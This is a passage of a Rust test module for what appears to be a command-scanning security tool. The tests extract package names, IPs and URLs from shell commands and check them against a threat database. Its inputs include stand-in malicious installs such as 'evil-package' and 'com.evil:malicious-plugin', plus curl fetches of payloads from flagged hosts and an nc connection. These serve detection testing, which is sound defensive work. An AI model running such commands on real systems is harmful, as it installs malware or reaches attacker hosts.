            ("npx -p=evil-package@1.0.0 entrypoint", 1),
        ] {
            let pkgs = tokenize_and_extract(command);
            assert_eq!(pkgs.len(), count, "attached form missed: {command}");
            assert_eq!(pkgs[0].name, "evil-package");
            assert_eq!(pkgs[0].version, VersionIntent::Exact("1.0.0".into()));
        }
    }

    #[test]
    fn npx_collects_every_explicit_package_before_the_entrypoint() {
        let pkgs = tokenize_and_extract(
            "npx --package safe-package -pevil-package@1.0.0 --package=@scope/tool run",
        );
        let names: Vec<&str> = pkgs.iter().map(|pkg| pkg.name.as_str()).collect();
        assert_eq!(names, ["safe-package", "evil-package", "@scope/tool"]);
    }

    #[test]
    fn npx_consumes_value_options_before_inferring_the_package() {
        let pkgs = tokenize_and_extract(
            "npx --registry https://registry.example --script-shell /bin/bash \
             --workspace app evil-package@1.0.0",
        );
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "evil-package");
    }

    #[test]
    fn npx_boolean_options_do_not_consume_the_inferred_package() {
        let pkgs = tokenize_and_extract("npx --yes --quiet evil-package@1.0.0");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "evil-package");

        for option in ["--expect-results", "--optional", "--production", "--color"] {
            let command = format!("npx {option} evil-package@1.0.0");
            let pkgs = tokenize_and_extract(&command);
            assert_eq!(
                pkgs.len(),
                1,
                "Boolean option consumed entrypoint: {option}"
            );
            assert_eq!(pkgs[0].name, "evil-package");
        }
    }

    #[test]
    fn npx_runs_the_word_behind_color() {
        // npx ends its own options at the first word behind a switch, so this
        // word is the package, also where npm would take it as the value.
        for (value, names) in [
            ("always", &["always", "evil-package"][..]),
            ("true", &["true", "evil-package"]),
            ("false", &["false", "evil-package"]),
            ("evil-package@1.0.0", &["evil-package"]),
        ] {
            let command = format!("npx --color {value} evil-package@1.0.0");
            let pkgs = tokenize_and_extract(&command);
            let found: Vec<&str> = pkgs.iter().map(|pkg| pkg.name.as_str()).collect();
            assert_eq!(found, names, "{command}");
        }
        let pkgs = tokenize_and_extract("npm exec --color always evil-package@1.0.0");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "evil-package");
    }

    #[test]
    fn npx_call_value_is_not_inferred_as_a_package() {
        for command in ["npx --call evil-package", "npx -cevil-package"] {
            assert!(
                tokenize_and_extract(command).is_empty(),
                "call command text is not a package: {command}"
            );
        }
    }

    #[test]
    fn npx_options_after_the_entrypoint_belong_to_the_child() {
        let pkgs = tokenize_and_extract("npx safe-package --package=evil-package@1.0.0");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "safe-package");
    }

    #[test]
    fn npx_double_dash_starts_the_inferred_package() {
        let pkgs = tokenize_and_extract("npx -- evil-package@1.0.0 --yes");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "evil-package");
    }

    #[test]
    fn npm_install_skips_save_dev() {
        let pkgs = tokenize_and_extract("npm install --save-dev jest");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "jest");
    }

    #[test]
    fn npm_install_multiple() {
        let pkgs = tokenize_and_extract("npm install react react-dom");
        assert_eq!(pkgs.len(), 2);
        assert_eq!(pkgs[0].name, "react");
        assert_eq!(pkgs[1].name, "react-dom");
    }

    #[test]
    fn cargo_install() {
        let pkgs = tokenize_and_extract("cargo install ripgrep");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::Crates);
        assert_eq!(pkgs[0].name, "ripgrep");
        assert_eq!(pkgs[0].version, VersionIntent::Unspecified);
    }

    #[test]
    fn cargo_add() {
        let pkgs = tokenize_and_extract("cargo add serde");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "serde");
    }

    #[test]
    fn cargo_add_with_version() {
        // Cargo's plain `serde@1.0.193` is a caret REQUIREMENT (^1.0.193), not an exact
        // pin: resolution selects the highest compatible release, so it is a Constraint
        // (matching then resolves the real installed version, not the literal lower bound).
        let pkgs = tokenize_and_extract("cargo add serde@1.0.193");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "serde");
        assert!(
            matches!(&pkgs[0].version, VersionIntent::Constraint { raw, .. } if raw == "1.0.193"),
            "cargo add serde@1.0.193 is a caret constraint, got {:?}",
            pkgs[0].version
        );
    }

    #[test]
    fn cargo_add_equals_is_an_exact_pin() {
        // Cargo's `=` operator IS an exact pin.
        let pkgs = tokenize_and_extract("cargo add serde@=1.0.193");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].version, VersionIntent::Exact("1.0.193".to_string()));
    }

    /// `cargo help install`: a plain version "will install exactly that
    /// version; it is not treated as a caret requirement".
    #[test]
    fn cargo_install_takes_a_plain_version_literally() {
        for command in [
            "cargo install ripgrep@14.0.0",
            "cargo install ripgrep --version 14.0.0",
            "cargo install --version 14.0.0 ripgrep",
            "cargo install --locked --version=14.0.0 ripgrep",
            "cargo +stable install --vers 14.0.0 ripgrep",
            "cargo add ripgrep@=14.0.0",
        ] {
            let pkgs = tokenize_and_extract(command);
            assert_eq!(pkgs.len(), 1, "{command}");
            assert_eq!(pkgs[0].name, "ripgrep");
            let exact = VersionIntent::Exact("14.0.0".to_string());
            assert_eq!(pkgs[0].version, exact, "{command}");
        }
        for command in [
            "cargo install ripgrep@^14.0.0",
            "cargo install ripgrep --version ~14.0",
            "cargo binstall ripgrep@14.0.0",
        ] {
            let pkgs = tokenize_and_extract(command);
            assert!(
                matches!(&pkgs[..], [one] if matches!(one.version, VersionIntent::Constraint { .. })),
                "{command}: {pkgs:?}"
            );
        }
    }

    #[test]
    fn cargo_option_values_are_not_crates() {
        for command in [
            "cargo add serde -F derive",
            "cargo add serde --features derive --package app",
            "cargo add serde --rename json --manifest-path Cargo.toml",
            "cargo install -f serde",
        ] {
            let pkgs = tokenize_and_extract(command);
            let names: Vec<_> = pkgs.iter().map(|p| p.name.as_str()).collect();
            assert_eq!(names, ["serde"], "{command}");
        }
    }

    #[test]
    fn cargo_binstall_never_reads_an_option_value_as_a_crate() {
        for option in [
            "--github-token",
            "--mirror",
            "--targets",
            "--strategies",
            "--install-path",
            "--log-level",
            "--an-option-of-a-later-version",
        ] {
            let input = format!("cargo binstall {option} ghp_EXAMPLEONLY ripgrep");
            let names: Vec<_> = extract_packages_from_input(&input, ShellType::Posix)
                .into_iter()
                .map(|package| package.name)
                .collect();
            assert_eq!(names, ["ripgrep"], "{input}");
        }
        for input in [
            "cargo binstall --no-confirm --locked ripgrep",
            "cargo binstall -y ripgrep",
            "cargo binstall -- ripgrep",
            "cargo binstall ripgrep --github-token=ghp_EXAMPLEONLY",
        ] {
            let packages = extract_packages_from_input(input, ShellType::Posix);
            assert_eq!(packages.len(), 1, "{input}");
            assert_eq!(packages[0].name, "ripgrep", "{input}");
        }
    }

    #[test]
    fn cargo_skips_git_url() {
        let pkgs = tokenize_and_extract("cargo install --git https://github.com/user/repo");
        assert!(pkgs.is_empty());
    }

    #[test]
    fn cargo_build_not_install() {
        let pkgs = tokenize_and_extract("cargo build --release");
        assert!(pkgs.is_empty());
    }

    #[test]
    fn gem_install() {
        let pkgs = tokenize_and_extract("gem install rails");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::RubyGems);
        assert_eq!(pkgs[0].name, "rails");
    }

    #[test]
    fn gem_install_with_version_flag() {
        let pkgs = tokenize_and_extract("gem install rails --version 7.0.0");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "rails");
        assert_eq!(pkgs[0].version, VersionIntent::Exact("7".to_string()));
    }

    #[test]
    fn gem_install_with_colon_version() {
        let pkgs = tokenize_and_extract("gem install rails:7.0.0");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "rails");
        assert_eq!(pkgs[0].version, VersionIntent::Exact("7".to_string()));
    }

    #[test]
    fn go_get() {
        let pkgs = tokenize_and_extract("go get github.com/gin-gonic/gin");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::Go);
        assert_eq!(pkgs[0].name, "github.com/gin-gonic/gin");
        assert_eq!(pkgs[0].version, VersionIntent::Unspecified);
    }

    #[test]
    fn go_get_with_version() {
        let pkgs = tokenize_and_extract("go get github.com/gin-gonic/gin@v1.9.1");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "github.com/gin-gonic/gin");
        // Go's `v`-prefixed module version is kept as an exact pin.
        assert_eq!(pkgs[0].version, VersionIntent::Exact("v1.9.1".to_string()));
    }

    #[test]
    fn go_install() {
        let pkgs = tokenize_and_extract("go install golang.org/x/tools/gopls@latest");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "golang.org/x/tools/gopls");
        // `latest` is a dist-tag, not an exact version: an unparsed constraint.
        match &pkgs[0].version {
            VersionIntent::Constraint { raw, parsed } => {
                assert_eq!(raw, "latest");
                assert!(parsed.is_none());
            }
            other => panic!("expected Constraint, got {other:?}"),
        }
    }

    #[test]
    fn composer_require() {
        let pkgs = tokenize_and_extract("composer require monolog/monolog");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::Packagist);
        assert_eq!(pkgs[0].name, "monolog/monolog");
        assert_eq!(pkgs[0].version, VersionIntent::Unspecified);
    }

    #[test]
    fn composer_require_with_version() {
        let pkgs = tokenize_and_extract("composer require monolog/monolog:^3.0");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "monolog/monolog");
        // Composer's caret range is not in the parsed subset: unresolved constraint.
        match &pkgs[0].version {
            VersionIntent::Constraint { raw, parsed } => {
                assert_eq!(raw, "^3.0");
                assert!(parsed.is_none());
            }
            other => panic!("expected Constraint, got {other:?}"),
        }
    }

    #[test]
    fn dotnet_add_package() {
        let pkgs = tokenize_and_extract("dotnet add package Newtonsoft.Json");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::NuGet);
        assert_eq!(pkgs[0].name, "Newtonsoft.Json");
        assert_eq!(pkgs[0].version, VersionIntent::Unspecified);
    }

    #[test]
    fn dotnet_add_package_with_version() {
        let pkgs = tokenize_and_extract("dotnet add package Newtonsoft.Json --version 13.0.3");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "Newtonsoft.Json");
        assert_eq!(pkgs[0].version, VersionIntent::Exact("13.0.3".to_string()));
    }

    #[test]
    fn maven_plugin_coordinate_is_extracted() {
        let pkgs = tokenize_and_extract("mvn com.evil:malicious-plugin:1.0:run");
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::Maven);
        assert_eq!(pkgs[0].name, "com.evil:malicious-plugin");
        assert_eq!(pkgs[0].version, VersionIntent::Exact("1.0".to_string()));
    }

    #[test]
    fn maven_wrapper_dependency_get_coordinate_is_extracted() {
        let pkgs = tokenize_and_extract(
            "./mvnw dependency:get -Dartifact=com.evil:malicious-plugin:1.0:jar",
        );
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].name, "com.evil:malicious-plugin");
        assert_eq!(pkgs[0].version, VersionIntent::Exact("1.0".to_string()));
    }

    #[test]
    fn gradle_wrapper_coordinate_is_extracted() {
        let pkgs = tokenize_and_extract_for_shell(
            r"C:\repo\gradlew.bat com.evil:malicious-plugin:1.0",
            ShellType::Cmd,
        );
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::Maven);
        assert_eq!(pkgs[0].name, "com.evil:malicious-plugin");
    }

    #[test]
    fn other_managers_take_no_option_value_for_a_package() {
        for (command, expected) in [
            ("gem i rails", "rails"),
            ("gem install -N rails -n bin -P HighSecurity", "rails"),
            ("gem install -v 7.0.0 rails", "rails"),
            ("gem install rails -- --with-x y", "rails"),
            ("gem install ./rails-7.gem", ""),
            ("bundle add rails --group dev -r false", "rails"),
            ("bundle add rails --git https://example.com/rails.git", ""),
            ("bundle install", ""),
            (
                "go install -ldflags -s example.com/a@latest",
                "example.com/a",
            ),
            ("go get ./...", ""),
            ("go run example.com/a@v1.0.0 b", "example.com/a"),
            ("go run main.go b@c", ""),
            ("composer require a/b ^1.0 -d web ext-json", "a/b"),
            ("dotnet add web.csproj package A.B -f net9.0", "A.B"),
            ("dotnet package add A.B@1.0.0 --project web", "A.B"),
            ("dotnet tool install -g a.b --add-source feed", "a.b"),
            ("dotnet add reference web.csproj", ""),
            ("deno add npm:a@1 jsr:@b/c", "a"),
            ("deno run npm:a b", "a"),
            ("deno run npm:a npm:b", "a"),
            ("deno run -A app.ts npm:b", ""),
            ("deno serve --port 80 https://example.com/x npm:b", ""),
            ("deno run --preload ./x.ts --allow-net npm:a", "a"),
            ("deno run -c deno.json npm:a", "a"),
            ("deno compile -o a.js npm:a", "a"),
            ("deno install -g npm:a -- npm:b", "a"),
            ("deno cache main.ts npm:a", "a"),
            ("deno npm:a npm:b", "a"),
            ("deno test npm:a", ""),
            ("npm install --omit dev a", "a"),
            ("npm install --cpu x64 --loglevel silly a", "a"),
            ("npm install --save-dev a", "a"),
            ("pnpm add --filter web -D a", "a"),
            ("yarn add --cwd web a", "a"),
            ("bun add --cwd web --backend hardlink a", "a"),
            ("pnpm add --cache-dir x a", "a"),
            // Switches here, though npm has an option with a value like them.
            ("yarn add -C a", "a"),
            ("bun add --config a", "a"),
            ("pnpm add -m a", "a"),
        ] {
            let names: Vec<_> = tokenize_and_extract(command)
                .into_iter()
                .map(|package| package.name)
                .collect();
            assert_eq!(names.join(" "), expected, "{command}");
        }
        // Nobody knows whether this npm version gives the option a value.
        let either = tokenize_and_extract("npm install --some-newer-option a b");
        assert_eq!(either.len(), 2);
    }

    #[test]
    fn no_packages_in_ls() {
        let pkgs = tokenize_and_extract("ls -la");
        assert!(pkgs.is_empty());
    }

    #[test]
    fn no_packages_in_echo() {
        let pkgs = tokenize_and_extract("echo hello world");
        assert!(pkgs.is_empty());
    }

    #[test]
    fn piped_commands_both_extracted() {
        let pkgs = tokenize_and_extract("pip install requests && npm install lodash");
        assert_eq!(pkgs.len(), 2);
        assert_eq!(pkgs[0].ecosystem, Ecosystem::PyPI);
        assert_eq!(pkgs[0].name, "requests");
        assert_eq!(pkgs[1].ecosystem, Ecosystem::Npm);
        assert_eq!(pkgs[1].name, "lodash");
    }

    #[test]
    fn ipv4_bare() {
        let ip = extract_ipv4_from_token("1.2.3.4");
        assert_eq!(ip, Some(Ipv4Addr::new(1, 2, 3, 4)));
    }

    #[test]
    fn ipv4_with_user() {
        let ip = extract_ipv4_from_token("user@192.168.1.1");
        assert_eq!(ip, Some(Ipv4Addr::new(192, 168, 1, 1)));
    }

    #[test]
    fn ipv4_with_port() {
        let ip = extract_ipv4_from_token("10.0.0.1:22");
        assert_eq!(ip, Some(Ipv4Addr::new(10, 0, 0, 1)));
    }

    #[test]
    fn ipv4_with_user_and_port() {
        let ip = extract_ipv4_from_token("root@10.0.0.1:22");
        assert_eq!(ip, Some(Ipv4Addr::new(10, 0, 0, 1)));
    }

    #[test]
    fn ipv4_localhost() {
        let ip = extract_ipv4_from_token("127.0.0.1");
        assert_eq!(ip, Some(Ipv4Addr::new(127, 0, 0, 1)));
    }

    #[test]
    fn ipv4_not_an_ip() {
        let ip = extract_ipv4_from_token("hello");
        assert!(ip.is_none());
    }

    #[test]
    fn ipv4_partial_not_valid() {
        let ip = extract_ipv4_from_token("1.2.3");
        assert!(ip.is_none());
    }

    #[test]
    fn ipv4_out_of_range() {
        let ip = extract_ipv4_from_token("999.999.999.999");
        assert!(ip.is_none());
    }

    #[test]
    fn ipv6_not_matched() {
        assert!(extract_ipv4_from_token("::1").is_none());
        assert!(extract_ipv4_from_token("2001:db8::1").is_none());
        assert!(extract_ipv4_from_token("fe80::1%eth0").is_none());
    }

    #[test]
    fn ipv4_empty_string() {
        let ip = extract_ipv4_from_token("");
        assert!(ip.is_none());
    }

    #[test]
    fn ipv4_in_brackets() {
        let ip = extract_ipv4_from_token("[10.0.0.1]");
        assert_eq!(ip, Some(Ipv4Addr::new(10, 0, 0, 1)));
    }

    #[test]
    fn ipv4_shell_quotes_and_escapes_are_normalized() {
        for (token, shell) in [
            ("'203.0.113.50'", ShellType::Posix),
            (r#""203.0.113.50""#, ShellType::Posix),
            (r"203\.0\.113\.50", ShellType::Posix),
            ("$'203.0.113.50'", ShellType::Posix),
            ("'203.0.113.50'", ShellType::PowerShell),
            (r#""203.0.113.50""#, ShellType::Cmd),
        ] {
            assert_eq!(
                extract_ipv4_from_token_for_shell(token, shell),
                Some(Ipv4Addr::new(203, 0, 113, 50)),
                "quoted IP missed for {shell:?}: {token}"
            );
        }
    }

    #[test]
    fn quotes_that_survive_shell_evaluation_are_not_removed_twice() {
        assert!(
            extract_ipv4_from_token_for_shell(r#""'203.0.113.50'""#, ShellType::Posix).is_none()
        );
    }

    /// The database is opened exactly when the input holds something to look up.
    #[test]
    fn only_an_input_with_something_to_look_up_asks_for_the_db() {
        let asked = |input: &str, shell: ShellType| {
            let asked = std::cell::Cell::new(false);
            let extracted = crate::extract::extract_urls(input, shell);
            check_with(input, shell, &extracted, || {
                asked.set(true);
                None
            });
            asked.get()
        };
        for input in [
            "ls -la",
            "git status --short",
            "cargo test --workspace",
            "sudo rm -rf ./build && echo done",
            "sh -c 'cat notes.txt | sort'",
            "npm install",
        ] {
            assert!(!asked(input, ShellType::Posix), "{input}");
        }
        for input in [
            "npm install left-pad",
            "sudo sh -c 'pip install requests==2.0'",
            "curl https://example.com/a",
            "docker run alpine:3",
            "ssh root@192.0.2.7",
            "sh -c 'nc 192.0.2.7 80'",
            "cargo add serde",
        ] {
            assert!(asked(input, ShellType::Posix), "{input}");
        }
        assert!(!asked("Get-ChildItem", ShellType::PowerShell));
        assert!(asked("npm install left-pad", ShellType::PowerShell));
    }

    #[test]
    fn check_returns_empty_without_db() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let findings = check("pip install malicious-pkg", ShellType::Posix, &[], None);
        assert!(findings.is_empty(), "check() must be fail-open without DB");
    }

    #[test]
    fn command_to_threatdb_uses_registry_package_and_version_identity() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = test_signing_key();
        let mut writer = ThreatDbWriter::new(1_700_000_000, 88);
        for (eco, name, version) in [
            (Ecosystem::PyPI, "malware-pkg", "1.0rc1"),
            (Ecosystem::NuGet, "Newtonsoft.JSON", "13.0.3"),
            (Ecosystem::Crates, "partial_sort", "0.1.0"),
        ] {
            writer.add_package(
                eco,
                name,
                &[version],
                ThreatSource::OssfMalicious,
                Confidence::Confirmed,
                false,
                None,
            );
        }
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");

        for command in [
            "pip install Malware__Pkg==v1.0RC01",
            "dotnet add package newtonsoft.json --version 13.0.3",
            "cargo install Partial-Sort --version =0.1.0",
        ] {
            let findings = check(command, ShellType::Posix, &[], Some(&db));
            assert!(
                findings.iter().any(|finding| {
                    finding.rule_id == RuleId::ThreatMaliciousPackage
                        && finding.severity == Severity::Critical
                }),
                "{command}: {findings:?}"
            );
        }
    }

    #[test]
    fn overlapping_claims_enforce_strongest_evidence_in_both_formats_and_orders() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = SigningKey::from_bytes(&[23u8; 32]);
        for format in [ThreatDbFormat::V1, ThreatDbFormat::V2] {
            for all_versions_first in [false, true] {
                let mut writer = ThreatDbWriter::new(1_700_000_000, 95);
                let add_exact = |writer: &mut ThreatDbWriter| {
                    writer.add_package(
                        Ecosystem::PyPI,
                        "enforcement.pkg",
                        &["1.0"],
                        ThreatSource::OssfMalicious,
                        Confidence::Confirmed,
                        false,
                        Some("https://osv.dev/vulnerability/MAL-2026-0001"),
                    );
                };
                let add_all_versions = |writer: &mut ThreatDbWriter| {
                    writer.add_package(
                        Ecosystem::PyPI,
                        "enforcement__pkg",
                        &[],
                        ThreatSource::DatadogMalicious,
                        Confidence::Medium,
                        true,
                        Some("https://example.invalid/all-versions"),
                    );
                };
                if all_versions_first {
                    add_all_versions(&mut writer);
                    add_exact(&mut writer);
                } else {
                    add_exact(&mut writer);
                    add_all_versions(&mut writer);
                }
                let db = ThreatDb::from_bytes(
                    writer.build_format(format, &key).expect("build threat DB"),
                    0,
                )
                .expect("load threat DB");

                let exact_findings = check(
                    "pip install enforcement-pkg==1.0",
                    ShellType::Posix,
                    &[],
                    Some(&db),
                );
                let exact = exact_findings
                    .iter()
                    .find(|finding| finding.rule_id == RuleId::ThreatMaliciousPackage)
                    .expect("overlapping exact claim must produce a finding");
                assert_eq!(exact.severity, Severity::Critical);
                assert!(exact.description.contains("Specific version(s) affected."));
                let Evidence::ThreatIntel {
                    source,
                    confidence,
                    reference,
                    ..
                } = &exact.evidence[0]
                else {
                    panic!("expected threat-intel evidence");
                };
                assert_eq!(source, ThreatSource::OssfMalicious.label());
                assert_eq!(*confidence, Confidence::Confirmed);
                assert_eq!(
                    reference.as_deref(),
                    Some("https://osv.dev/vulnerability/MAL-2026-0001")
                );
                assert_eq!(
                    crate::verdict::action_from_findings(&exact_findings),
                    crate::verdict::Action::Block
                );

                let unrelated_findings = check(
                    "pip install enforcement-pkg==99.0",
                    ShellType::Posix,
                    &[],
                    Some(&db),
                );
                let unrelated = unrelated_findings
                    .iter()
                    .find(|finding| finding.rule_id == RuleId::ThreatMaliciousPackage)
                    .expect("all-version claim must cover an unrelated version");
                assert_eq!(unrelated.severity, Severity::Medium);
                assert!(unrelated.description.contains("All versions are affected."));
                let Evidence::ThreatIntel {
                    source,
                    confidence,
                    reference,
                    ..
                } = &unrelated.evidence[0]
                else {
                    panic!("expected threat-intel evidence");
                };
                assert_eq!(source, ThreatSource::DatadogMalicious.label());
                assert_eq!(*confidence, Confidence::Medium);
                assert_eq!(
                    reference.as_deref(),
                    Some("https://example.invalid/all-versions")
                );
                assert_eq!(
                    crate::verdict::action_from_findings(&unrelated_findings),
                    crate::verdict::Action::Warn
                );
            }
        }
    }

    #[test]
    fn digit_leading_resolver_selectors_emit_unresolved_warning() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = test_signing_key();
        let mut writer = ThreatDbWriter::new(1_700_000_000, 89);
        for (eco, name) in [
            (Ecosystem::Npm, "evil-npm"),
            (Ecosystem::Go, "example.com/evil-go"),
        ] {
            writer.add_package(
                eco,
                name,
                &[if eco == Ecosystem::Go {
                    "v1.2.3"
                } else {
                    "1.2.3"
                }],
                ThreatSource::OssfMalicious,
                Confidence::Confirmed,
                false,
                None,
            );
        }
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");

        for command in [
            "npm install evil-npm@1stable",
            "go install example.com/evil-go@123abc",
        ] {
            let findings = check(command, ShellType::Posix, &[], Some(&db));
            assert!(
                findings.iter().any(|finding| {
                    finding.rule_id == RuleId::ThreatUnresolvedMaliciousPackage
                        && finding.severity == Severity::Medium
                }),
                "{command}: {findings:?}"
            );
            assert!(!findings
                .iter()
                .any(|finding| finding.rule_id == RuleId::ThreatMaliciousPackage));
        }
    }

    #[test]
    fn hostname_rule_urlhaus_maps_to_malicious_url() {
        let (rule, sev, _) = hostname_rule_for_source(threatdb::ThreatSource::Urlhaus);
        assert_eq!(rule, RuleId::ThreatMaliciousUrl);
        assert_eq!(sev, Severity::High);
    }

    #[test]
    fn trailing_dot_hostname_alias_remains_a_high_threat_match() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = test_signing_key();
        let mut writer = ThreatDbWriter::new(1_700_000_000, 97);
        writer.add_hostname("malicious.example", ThreatSource::Urlhaus);
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");
        let command = "curl https://MALICIOUS.EXAMPLE./payload";
        let extracted = crate::extract::extract_urls(command, ShellType::Posix);

        let findings = check(command, ShellType::Posix, &extracted, Some(&db));
        let finding = findings
            .iter()
            .find(|finding| finding.rule_id == RuleId::ThreatMaliciousUrl)
            .expect("the command-facing lookup must match a DNS-equivalent trailing-dot alias");
        assert_eq!(finding.severity, Severity::High);
        assert_eq!(
            crate::verdict::action_from_findings(&findings),
            crate::verdict::Action::Block
        );
    }

    #[test]
    fn an_emerging_threats_hostname_warns_and_a_reviewed_one_blocks() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = test_signing_key();
        let mut writer = ThreatDbWriter::new(1_700_000_000, 97);
        writer.add_hostname("watched.example", ThreatSource::EmergingThreats);
        writer.add_hostname("reviewed.example", ThreatSource::ExfilEndpoint);
        writer.add_hostname("cdn.reviewed.example", ThreatSource::EmergingThreats);
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");
        for (host, action) in [
            ("cdn.watched.example", crate::verdict::Action::Warn),
            ("reviewed.example", crate::verdict::Action::Block),
            ("a.cdn.reviewed.example", crate::verdict::Action::Block),
        ] {
            let command = format!("curl https://{host}/update");
            let extracted = crate::extract::extract_urls(&command, ShellType::Posix);
            let findings = check(&command, ShellType::Posix, &extracted, Some(&db));
            assert!(findings
                .iter()
                .any(|finding| finding.rule_id == RuleId::ThreatMaliciousUrl));
            assert_eq!(crate::verdict::action_from_findings(&findings), action);
        }
    }

    #[test]
    fn hostname_rule_phishing_sources_map_to_phishing_url() {
        for source in [
            threatdb::ThreatSource::PhishingArmy,
            threatdb::ThreatSource::PhishTank,
        ] {
            let (rule, sev, _) = hostname_rule_for_source(source);
            assert_eq!(rule, RuleId::ThreatPhishingUrl);
            assert_eq!(sev, Severity::High);
        }
    }

    #[test]
    fn hostname_rule_threatfox_maps_to_ioc() {
        let (rule, sev, _) = hostname_rule_for_source(threatdb::ThreatSource::ThreatFoxIoc);
        assert_eq!(rule, RuleId::ThreatThreatFoxIoc);
        assert_eq!(sev, Severity::High);
    }

    #[test]
    fn ip_rule_tor_exit_maps_to_medium() {
        let (rule, sev, _) = ip_rule_for_source(threatdb::ThreatSource::TorExit);
        assert_eq!(rule, RuleId::ThreatTorExitNode);
        assert_eq!(sev, Severity::Medium);
    }

    #[test]
    fn ip_rule_threatfox_maps_to_ioc() {
        let (rule, sev, _) = ip_rule_for_source(threatdb::ThreatSource::ThreatFoxIoc);
        assert_eq!(rule, RuleId::ThreatThreatFoxIoc);
        assert_eq!(sev, Severity::High);
    }

    #[test]
    fn ip_rule_feodo_maps_to_malicious_ip() {
        let (rule, sev, _) = ip_rule_for_source(threatdb::ThreatSource::FeodoTracker);
        assert_eq!(rule, RuleId::ThreatMaliciousIp);
        assert_eq!(sev, Severity::High);
    }

    #[test]
    fn digitalside_maps_to_generic_malicious_rules() {
        // DigitalSide is a generic IoC feed: hostnames route to ThreatMaliciousUrl
        // and IPs to ThreatMaliciousIp, both High, like the other IoC sources.
        let (host_rule, host_sev, _) =
            hostname_rule_for_source(threatdb::ThreatSource::DigitalSide);
        assert_eq!(host_rule, RuleId::ThreatMaliciousUrl);
        assert_eq!(host_sev, Severity::High);

        let (ip_rule, ip_sev, _) = ip_rule_for_source(threatdb::ThreatSource::DigitalSide);
        assert_eq!(ip_rule, RuleId::ThreatMaliciousIp);
        assert_eq!(ip_sev, Severity::High);
    }
    #[test]
    fn curl_empty_hex_dns_indicator_survives_ingestion_and_lookup() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = test_signing_key();
        let mut writer = ThreatDbWriter::new(1_700_000_000, 97);
        writer.add_hostname("0x7f.0x", ThreatSource::Urlhaus);
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");
        assert!(db.check_hostname("0x7f.0x").is_some());
        assert!(db.check_hostname("127.0.0.0").is_none());
        let input = "curl http://0x7f.0x/path";
        let extracted = crate::extract::extract_urls(input, ShellType::Posix);
        assert!(check(input, ShellType::Posix, &extracted, Some(&db))
            .iter()
            .any(|finding| finding.rule_id == RuleId::ThreatMaliciousUrl));
        let backing = crate::engine::build_dsl_backing(
            input,
            ShellType::Posix,
            crate::extract::ScanContext::Exec,
            &extracted,
            Some(&db),
        );
        assert_eq!(
            backing.as_eval_context(None, None).urls[0].reputation,
            crate::custom_rule_dsl::Reputation::Malicious
        );
    }
}
